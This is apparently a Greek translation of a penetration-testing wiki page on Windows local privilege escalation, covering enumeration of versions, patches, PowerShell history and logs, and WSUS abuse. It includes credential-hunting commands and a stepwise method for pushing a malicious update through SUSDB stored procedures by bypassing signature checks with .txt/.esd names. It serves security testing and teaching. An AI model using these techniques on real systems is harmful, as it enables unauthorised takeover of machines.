# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Κλιμάκωση προνομίων σε τοπικό σύστημα Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Καλύτερο εργαλείο για την αναζήτηση διανυσμάτων τοπικής κλιμάκωσης προνομίων στα Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Αυτή η σελίδα συγκεντρώνει γενικές μεθοδολογίες κλιμάκωσης προνομίων στα Windows από αρκετούς θεμελιώδεις οδηγούς.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Η πρακτική ροή απαρίθμησης βασίζεται επίσης σε εργαστήρια της κοινότητας και λίστες ελέγχου.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Το ιστορικό υλικό επιθέσεων περιλαμβάνει την παρουσίαση του DerbyCon για την κλιμάκωση προνομίων στα Windows.<sup>[[5]](#references)</sup>

Για μια συνοπτική ανασκόπηση, χρησιμοποιήστε τη [λίστα ελέγχου κλιμάκωσης τοπικών προνομίων](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Αρχική θεωρία των Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Διακριτικά πρόσβασης

**Αν δεν γνωρίζετε τι είναι τα διακριτικά πρόσβασης των Windows, διαβάστε την ακόλουθη σελίδα πριν συνεχίσετε:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL — DACL/SACL/ACE

**Για περισσότερες πληροφορίες σχετικά με τις ACL — DACL/SACL/ACE, δείτε την ακόλουθη σελίδα:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Επίπεδα ακεραιότητας

**Αν δεν γνωρίζετε τι είναι τα επίπεδα ακεραιότητας στα Windows, διαβάστε την ακόλουθη σελίδα πριν συνεχίσετε:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Μηχανισμοί ασφαλείας των Windows

Στα Windows υπάρχουν διάφορα στοιχεία που θα μπορούσαν να **σας εμποδίσουν να απαριθμήσετε το σύστημα**, να εκτελέσετε εκτελέσιμα αρχεία ή ακόμη και να **εντοπίσουν τις δραστηριότητές σας**. Πρέπει να **διαβάσετε** την ακόλουθη **σελίδα** και να **απαριθμήσετε** όλους αυτούς τους **αμυντικούς** **μηχανισμούς** πριν ξεκινήσετε την απαρίθμηση για την κλιμάκωση προνομίων:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Η φυσική πρόσβαση μπορεί επίσης να μετατρέψει μια επεξεργασία UEFI NVRAM εκτός σύνδεσης σε αλυσίδα DMA πριν από την εκκίνηση και τροποποίησης μνήμης των Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Προστασία διαχειριστή / αθόρυβη ανύψωση δικαιωμάτων UIAccess

Οι διεργασίες UIAccess που εκκινούνται μέσω του `RAiLaunchAdminProcess` μπορούν να αποτελέσουν αντικείμενο κατάχρησης για την απόκτηση High IL χωρίς προτροπές, όταν παρακάμπτονται οι έλεγχοι ασφαλών διαδρομών του AppInfo. Δείτε εδώ τη σχετική ροή εργασιών παράκαμψης UIAccess/Προστασίας διαχειριστή:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Η διάδοση του μητρώου προσβασιμότητας της Ασφαλούς επιφάνειας εργασίας μπορεί να αποτελέσει αντικείμενο κατάχρησης για αυθαίρετη εγγραφή στο μητρώο ως SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Οι πρόσφατες εκδόσεις των Windows εισήγαγαν επίσης μια διαδρομή LPE μέσω **SMB σε αυθαίρετη θύρα** , όπου ένας τοπικός έλεγχος ταυτότητας NTLM με αυξημένα προνόμια ανακλάται μέσω μιας επαναχρησιμοποιημένης σύνδεσης TCP SMB:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Πληροφορίες συστήματος

Για τοπική απογραφή από μια υπάρχουσα συνεδρία PowerShell, ανατρέξτε στην ενότητα [Απαρίθμηση των Windows με .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Αυτά τα παραδείγματα συμπληρώνουν τους παρακάτω ελέγχους χωρίς να εκκινούν ξεχωριστά εκτελέσιμα αρχεία απαρίθμησης.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Απαρίθμηση πληροφοριών έκδοσης

Ελέγξτε αν η έκδοση των Windows έχει γνωστές ευπάθειες (ελέγξτε επίσης τις εγκατεστημένες ενημερώσεις κώδικα).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Εκμεταλλεύσεις ανά έκδοση

Αυτός ο [ιστότοπος](https://msrc.microsoft.com/update-guide/vulnerability) είναι χρήσιμος για την αναζήτηση λεπτομερών πληροφοριών σχετικά με τις ευπάθειες ασφαλείας της Microsoft. Αυτή η βάση δεδομένων περιλαμβάνει περισσότερες από 4.700 ευπάθειες ασφαλείας, αναδεικνύοντας την **τεράστια επιφάνεια επίθεσης** που παρουσιάζει ένα περιβάλλον Windows.

**Στο σύστημα**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Το Winpeas έχει ενσωματωμένο το watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — καταγράφει την έκδοση του λειτουργικού συστήματος, τις εγκατεστημένες ενημερώσεις και πιθανά σχετικά ενημερωτικά δελτία· επαληθεύστε το ακριβές προϊόν και τις ενημερώσεις που τις αντικαθιστούν προτού θεωρήσετε ότι ένα εύρημα ισχύει.

Για μια τοπική εκμετάλλευση που αφορά συγκεκριμένη έκδοση, ελέγξτε την **αρχιτεκτονική της διεργασίας που εκτελείται** , καθώς και την αρχιτεκτονική του λειτουργικού συστήματος. Σε Windows 64 bit, μια διεργασία 32 bit υπόκειται στην [ανακατεύθυνση συστήματος αρχείων WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): το `%windir%\System32` συνήθως αντιστοιχεί στον κατάλογο συστήματος 32 bit, ενώ το `%windir%\Sysnative` παρέχει σε αυτήν τη διεργασία πρόσβαση στον εγγενή κατάλογο συστήματος. Το ψευδώνυμο δεν είναι διαθέσιμο σε διεργασία 64 bit. Η έκδοση του λειτουργικού συστήματος ή η πιθανότητα να λείπει μια ενημέρωση KB δεν αποδεικνύει ότι είναι δυνατή η εκμετάλλευση· συγκρίνετε την έκδοση που εκτελείται, την εγκατεστημένη ενημέρωση ή την ενημέρωση που την αντικαθιστά, την αρχιτεκτονική της διεργασίας, καθώς και τις προϋποθέσεις εκμετάλλευσης με το [ενημερωτικό δελτίο ασφαλείας της Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) για το συγκεκριμένο ζήτημα.

Για παράδειγμα καταστροφής μνήμης υπηρεσίας, δείτε τις [μετατοπίσεις στον δακτύλιο κοινόχρηστης μνήμης MIDI που ελέγχει ο πελάτης](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Οι δημοσιευμένες μετατοπίσεις στοίβας ισχύουν μόνο για την έκδοση που δοκιμάστηκε· η απόκτηση πρόσβασης ως `LOCAL SERVICE` διαφέρει από το επόμενο βήμα [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) για την απόκτηση πρόσβασης ως `SYSTEM`.<sup>[[44]](#references)</sup>

**Τοπικά, με πληροφορίες συστήματος**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Αποθετήρια εκμεταλλεύσεων στο GitHub:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Περιβάλλον

Υπάρχουν αποθηκευμένα διαπιστευτήρια ή χρήσιμες πληροφορίες στις μεταβλητές περιβάλλοντος;

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Ιστορικό PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Ένα εγγράψιμο [προφίλ PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) αποτελεί ξεχωριστή ένδειξη για εκτέλεση κατά την εκκίνηση· ελέγξτε αν κάποιος χρήστης με περισσότερα δικαιώματα φορτώνει πράγματι αυτό το προφίλ, προτού το θεωρήσετε μέσο κλιμάκωσης δικαιωμάτων.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Αρχεία καταγραφής μεταγραφής PowerShell

Μπορείτε να μάθετε πώς να το ενεργοποιήσετε στο [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

Το `C:\Transcripts` είναι απλώς ένα παράδειγμα. Η [πολιτική καταγραφής μεταγραφών του PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) αποθηκεύει συνήθως τα αρχεία στον φάκελο «Έγγραφα» κάθε χρήστη, αλλά μια ρύθμιση `OutputDirectory` ή η εντολή `Start-Transcript -OutputDirectory` μπορεί να ανακατευθύνει τα αρχεία σε κοινόχρηστο ή κρυφό φάκελο. Πριν εξετάσετε μια μεταγραφή, ελέγξτε την πραγματική διαδρομή εξόδου και τις ACL του αρχείου: ενδέχεται να περιέχει ορίσματα εντολών και έξοδο, συμπεριλαμβανομένων διαπιστευτηρίων. Ένα αναγνώσιμο transcript αποτελεί ένδειξη μόνο όταν το περιεχόμενό του αποκαλύπτει μια αξιοποιήσιμη ταυτότητα με υψηλότερα δικαιώματα και αυτή η ταυτότητα μπορεί να συνδεθεί στο σχετικό περιβάλλον.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Καταγραφή λειτουργικών μονάδων PowerShell

Καταγράφονται λεπτομέρειες των εκτελέσεων αγωγών του PowerShell, συμπεριλαμβανομένων των εντολών που εκτελέστηκαν, των κλήσεων εντολών και τμημάτων σεναρίων. Ωστόσο, ενδέχεται να μην καταγράφονται όλες οι λεπτομέρειες εκτέλεσης και τα αποτελέσματα εξόδου.

Για να το ενεργοποιήσετε, ακολουθήστε τις οδηγίες της ενότητας «Transcript files» της τεκμηρίωσης και επιλέξτε **«Module Logging»** αντί για **«Powershell Transcription»**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Για να δείτε τα 15 πιο πρόσφατα συμβάντα από τα αρχεία καταγραφής του PowerShell, μπορείτε να εκτελέσετε:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Καταγραφή μπλοκ σεναρίου**

Καταγράφεται πλήρες αρχείο καταγραφής της δραστηριότητας και του περιεχομένου της εκτέλεσης του σεναρίου, διασφαλίζοντας ότι τεκμηριώνεται κάθε μπλοκ κώδικα καθώς εκτελείται. Αυτή η διαδικασία διατηρεί ένα ολοκληρωμένο ίχνος ελέγχου κάθε δραστηριότητας, χρήσιμο για την εγκληματολογική ανάλυση και τη διερεύνηση κακόβουλης συμπεριφοράς. Με την τεκμηρίωση όλης της δραστηριότητας κατά την εκτέλεση, παρέχονται λεπτομερείς πληροφορίες για τη διαδικασία.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Τα συμβάντα καταγραφής για το Script Block βρίσκονται στο Πρόγραμμα προβολής συμβάντων των Windows, στη διαδρομή: **Αρχεία καταγραφής εφαρμογών και υπηρεσιών > Microsoft > Windows > PowerShell > Λειτουργικό**.\
Για να δείτε τα 20 πιο πρόσφατα συμβάντα, μπορείτε να χρησιμοποιήσετε:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Ρυθμίσεις Internet

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Μονάδες δίσκου

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Οι προηγούμενες οδηγίες συνόψιζαν τον κίνδυνο ως εξής:

Μπορείτε να παραβιάσετε το σύστημα, αν οι ενημερώσεις ζητούνται μέσω http και όχι http**S** .

Ένα τελικό σημείο WSUS μέσω HTTP αποτελεί ένδειξη για διερεύνηση πιθανής υποκλοπής μεταδεδομένων ενημερώσεων. Η εκμετάλλευση εξαρτάται επίσης από το αν ο υπολογιστής-πελάτης χρησιμοποιεί αυτόν τον διακομιστή WSUS, αν κάποιος εισβολέας μπορεί να υποκλέψει ή να ελέγξει την κίνησή του, καθώς και από τις πολιτικές εμπιστοσύνης και εγκατάστασης ενημερώσεων του υπολογιστή-πελάτη. Η διεύθυνση URL από μόνη της δεν τεκμηριώνει εκτέλεση κώδικα. [Η Microsoft συνιστά τη χρήση TLS για τα μεταδεδομένα WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Ξεκινήστε ελέγχοντας αν το δίκτυο χρησιμοποιεί ενημέρωση WSUS χωρίς SSL, εκτελώντας την ακόλουθη εντολή στο cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Ή την ακόλουθη εντολή στο PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Αν λάβετε μια απάντηση όπως κάποια από τις εξής:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Και αν το `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` ή το `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` είναι ίσο με `1`.

Η αρχική δήλωση σχετικά με τη δυνατότητα εφαρμογής ήταν:

Τότε, **είναι εκμεταλλεύσιμο.** Αν η τελευταία τιμή μητρώου είναι ίση με 0, τότε η καταχώριση WSUS θα αγνοηθεί.

Όταν το `UseWUServer` είναι `1`, το Windows Update χρησιμοποιεί την παραμετροποιημένη υπηρεσία intranet. Αυτό επιβεβαιώνει μια προϋπόθεση για τη διαδρομή υποκλοπής HTTP, αλλά δεν αποδεικνύει ότι είναι δυνατή η υποκλοπή, η αποδοχή κακόβουλων ενημερώσεων ή η εγκατάσταση με αυξημένα δικαιώματα. Όταν είναι `0`, αυτή η συγκεκριμένη ρυθμισμένη διεύθυνση WSUS δεν επιλέγεται από την εν λόγω πολιτική.

Για να εκμεταλλευτείτε αυτές τις ευπάθειες, μπορείτε να χρησιμοποιήσετε εργαλεία όπως τα: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- Πρόκειται για οπλοποιημένα σκριπτ εκμετάλλευσης MiTM, που εισάγουν «ψεύτικες» ενημερώσεις σε μη κρυπτογραφημένη κίνηση WSUS.

Διαβάστε την έρευνα εδώ:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Διαβάστε την πλήρη αναφορά εδώ**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Βασικά, αυτό είναι το κενό που εκμεταλλεύεται αυτό το σφάλμα:

> Αν μπορούμε να τροποποιήσουμε τον τοπικό διακομιστή μεσολάβησης του χρήστη μας και το Windows Update χρησιμοποιεί τον διακομιστή μεσολάβησης που έχει ρυθμιστεί στις ρυθμίσεις του Internet Explorer, τότε μπορούμε να εκτελέσουμε το [PyWSUS](https://github.com/GoSecure/pywsus) τοπικά, να υποκλέψουμε τη δική μας κίνηση και να εκτελέσουμε κώδικα ως χρήστης με αυξημένα δικαιώματα στο σύστημά μας.
>
> Επιπλέον, επειδή η υπηρεσία WSUS χρησιμοποιεί τις ρυθμίσεις του τρέχοντος χρήστη, χρησιμοποιεί και τον χώρο αποθήκευσης πιστοποιητικών του. Αν δημιουργήσουμε ένα αυτοϋπογεγραμμένο πιστοποιητικό για το όνομα κεντρικού υπολογιστή WSUS και το προσθέσουμε στον χώρο αποθήκευσης πιστοποιητικών του τρέχοντος χρήστη, θα μπορέσουμε να υποκλέψουμε τόσο την κίνηση HTTP όσο και την κίνηση HTTPS του WSUS. Το WSUS δεν χρησιμοποιεί μηχανισμούς τύπου HSTS για να εφαρμόσει επικύρωση πιστοποιητικού τύπου «εμπιστοσύνη κατά την πρώτη χρήση». Αν ο χρήστης εμπιστεύεται το παρουσιαζόμενο πιστοποιητικό και αυτό έχει το σωστό όνομα κεντρικού υπολογιστή, η υπηρεσία θα το αποδεχτεί.

Μπορείτε να εκμεταλλευτείτε αυτήν την ευπάθεια με το εργαλείο [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (μόλις διατεθεί ελεύθερα).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Ενημερώσεις που ελέγχονται από διαχειριστή WSUS

Υπάρχει ξεχωριστή διαδρομή όταν η τρέχουσα ταυτότητα μπορεί να **δημοσιεύει και να εγκρίνει** ενημερώσεις σε έναν διακομιστή WSUS. Ελέγξτε την πραγματική συμμετοχή στην ομάδα `WSUS Administrators` του διακομιστή και τυχόν εκχωρημένα δικαιώματα WSUS και, στη συνέχεια, εντοπίστε την ομάδα υπολογιστών-πελατών που θα λάβει μια εγκεκριμένη ενημέρωση. [Η Microsoft απαιτεί δικαιώματα διαχειριστή WSUS για την έγκριση ενημερώσεων](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), και [τεκμηριώνει τη σχέση εμπιστοσύνης για τη δημοσίευση](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): οι υπολογιστές-πελάτες πρέπει να εμπιστεύονται το πιστοποιητικό υπογραφής που χρησιμοποιείται για τοπικά δημοσιευμένο περιεχόμενο. Πριν θεωρήσετε ότι πρόκειται για διαδρομή κλιμάκωσης δικαιωμάτων, επιβεβαιώστε ότι η υποψήφια ενημέρωση είναι υπογεγραμμένη και γίνεται αποδεκτή, εφαρμόζεται στον στόχο και εγκαθίσταται σε περιβάλλον με περισσότερα δικαιώματα. Μια τιμή HTTP `WUServer` ή ένα όνομα ομάδας από μόνα τους δεν τεκμηριώνουν ότι πληρούνται αυτές οι προϋποθέσεις.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Κατάχρηση προσαρμοσμένων ενημερώσεων SUSDB: μη υπογεγραμμένα ωφέλιμα φορτία μέσω `.txt`/`.esd`

Αυτή είναι μια διαφορετική αστοχία ορίου εμπιστοσύνης από την υποκλοπή σύνδεσης HTTP WSUS: η προϋπόθεση είναι να υπάρχει επαρκής πρόσβαση στις **αποθηκευμένες διαδικασίες της βάσης δεδομένων WSUS (`SUSDB`)** , ώστε να δημοσιευτεί και να εγκριθεί μια προσαρμοσμένη ενημέρωση. Μια πρακτική διαδρομή αρχικής πρόσβασης είναι η αναμετάδοση ενός λογαριασμού υπολογιστή ανάντη WSUS σε ξεχωριστό διακομιστή MSSQL που φιλοξενεί τη `SUSDB`· η ακριβής προϋπόθεση εξαρτάται από την ανάπτυξη, οπότε πρώτα καταγράψτε τα δικαιώματα `EXECUTE`, αντί να υποθέσετε ότι απαιτούνται δικαιώματα διαχειριστή SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Για τη διακριτή διαδρομή επίθεσης που αναμεταδίδει τον έλεγχο ταυτότητας πελάτη WSUS από HTTP/8530 σε LDAP, SMB ή AD CS, δείτε την ενότητα [Κατάχρηση του WSUS HTTP για αναμετάδοση NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Επιβεβαίωση της αναμετάδοσης προς εξωτερική βάση δεδομένων και των δικαιωμάτων διαδικασιών

Σε αναπτύξεις όπου το WSUS χρησιμοποιεί εξωτερικό SQL Server, ελέγξτε πρώτα αν ο λογαριασμός του διακομιστή WSUS μπορεί να πραγματοποιήσει έλεγχο ταυτότητας στη βάση δεδομένων και αν η αναμετάδοση NTLM φτάνει σε εκείνον τον ακροατή. Ο ρόλος SQL του διακομιστή ενδέχεται να επιτρέπει διαδικασίες δημοσίευσης ενημερώσεων, ακόμη κι όταν απαγορεύονται οι απευθείας εγγραφές σε πίνακες· μια αποτυχημένη εντολή `UPDATE` στη `SUSDB` δεν αποδεικνύει ότι έχει αποκλειστεί η δημοσίευση. Εξετάστε την ισχύουσα ταυτότητα, τη συμμετοχή σε ρόλους και τα δικαιώματα διαδικασιών σε μια εξουσιοδοτημένη περίοδο λειτουργίας SQL, πριν επιχειρήσετε μια προσαρμοσμένη ενημέρωση.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Οι ενεργοί ορισμοί διαδικασιών και το εγκατεστημένο `SoftwareDistributionPackage.xsd` είναι χρήσιμα για την ανακατασκευή έγκυρων μεταδεδομένων ενημέρωσης. Τόσο το γονικό πακέτο όσο και το θυγατρικό ωφέλιμο φορτίο χρειάζονται `UpdateIdentity` (τύπος τμήματος `1`), `LocalizedProperties` (`4`) και `ExtendedProperties` (`2`)· καταγράψτε το τοπικό αναγνωριστικό αναθεώρησης που επιστρέφει κάθε κλήση `spImportUpdate` και διατηρήστε συνεπή τη σχέση πακέτου, τα αθροίσματα ελέγχου, το μέγεθος, τη διεύθυνση URL περιεχομένου και την αναθεώρηση. Πρόκειται για μια ροή εργασίας δημοσίευσης με διατήρηση κατάστασης, επομένως μια επιτυχημένη κλήση αποθηκευμένης διαδικασίας από μόνη της δεν αποδεικνύει εκτέλεση από την πλευρά του πελάτη.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Δημιουργία, στόχευση και έγκριση της ενημέρωσης

Η ροή εργασίας προσαρμοσμένων ενημερώσεων χρησιμοποιεί νόμιμες διαδικασίες WSUS ως περιορισμένο API δημοσίευσης. Οι σημαντικές μεταβάσεις κατάστασης είναι οι εξής:<sup>[[38]](#references)</sup>

| Στάδιο | Σχετικές αποθηκευμένες διαδικασίες |
| --- | --- |
| Εισαγωγή μεταδεδομένων ενημέρωσης | `spImportUpdate` |
| Αποθήκευση τμημάτων XML για προαπαιτούμενα, τοπικές ρυθμίσεις και εκτεταμένες ιδιότητες | `spSaveXMLFragment` |
| Συσχέτιση του αθροίσματος ελέγχου περιεχομένου με τη διεύθυνση URL που ελέγχει ο επιτιθέμενος | `spSetBatchURL` |
| Απαρίθμηση/δημιουργία ομάδας υπολογιστών και προσθήκη του πελάτη | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Έγκριση εγκατάστασης για αυτήν την ομάδα | `spDeployUpdate` με `@actionID = 0` και `@isAssigned = 1` |

Το όνομα αρχείου, τα αθροίσματα ελέγχου, το μέγεθος και ο χειριστής `CommandLineInstallation` πρέπει να συμφωνούν σε όλα τα εισαγόμενα μεταδεδομένα/τμήματα. Αφού ορίσετε τη διεύθυνση URL περιεχομένου και την ομάδα-στόχο, η τελική έγκριση έχει την ακόλουθη μορφή· χρησιμοποιήστε νέα αναγνωριστικά ενημέρωσης, ομάδας και ανάπτυξης αντί να επαναχρησιμοποιήσετε τα παραδειγματικά GUID.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Παράκαμψη υπογραφής μέσω επέκτασης

Κανονικά, το WSUS απορρίπτει αυθαίρετο μη υπογεγραμμένο εκτελέσιμο περιεχόμενο. Στο `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, ωστόσο, η διαδρομή .NET `VerifyFile` ορίζει τη σημαία ελέγχου πιστοποιητικού σε false όταν το παρεχόμενο όνομα αρχείου τελειώνει σε `.txt` ή `.esd`· Στη συνέχεια παραλείπεται το `CheckCertificateSignature`, χωρίς να έχει πρώτα αποδειχθεί ότι τα bytes είναι κείμενο ή έγκυρη εικόνα ESD. Επομένως, ένα αμετάβλητο PE με όνομα, για παράδειγμα, `payload.exe.txt` μπορεί να περάσει την επαλήθευση περιεχομένου και αργότερα να εκκινηθεί από τον χειριστή εγκατάστασης της γραμμής εντολών της ενημέρωσης. Πρόκειται για σφάλμα σύγχυσης πολιτικής/τύπου, όχι για πλαστογράφηση υπογραφής.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Σταδιοποίηση συμβατή με BITS και αυτοματοποίηση

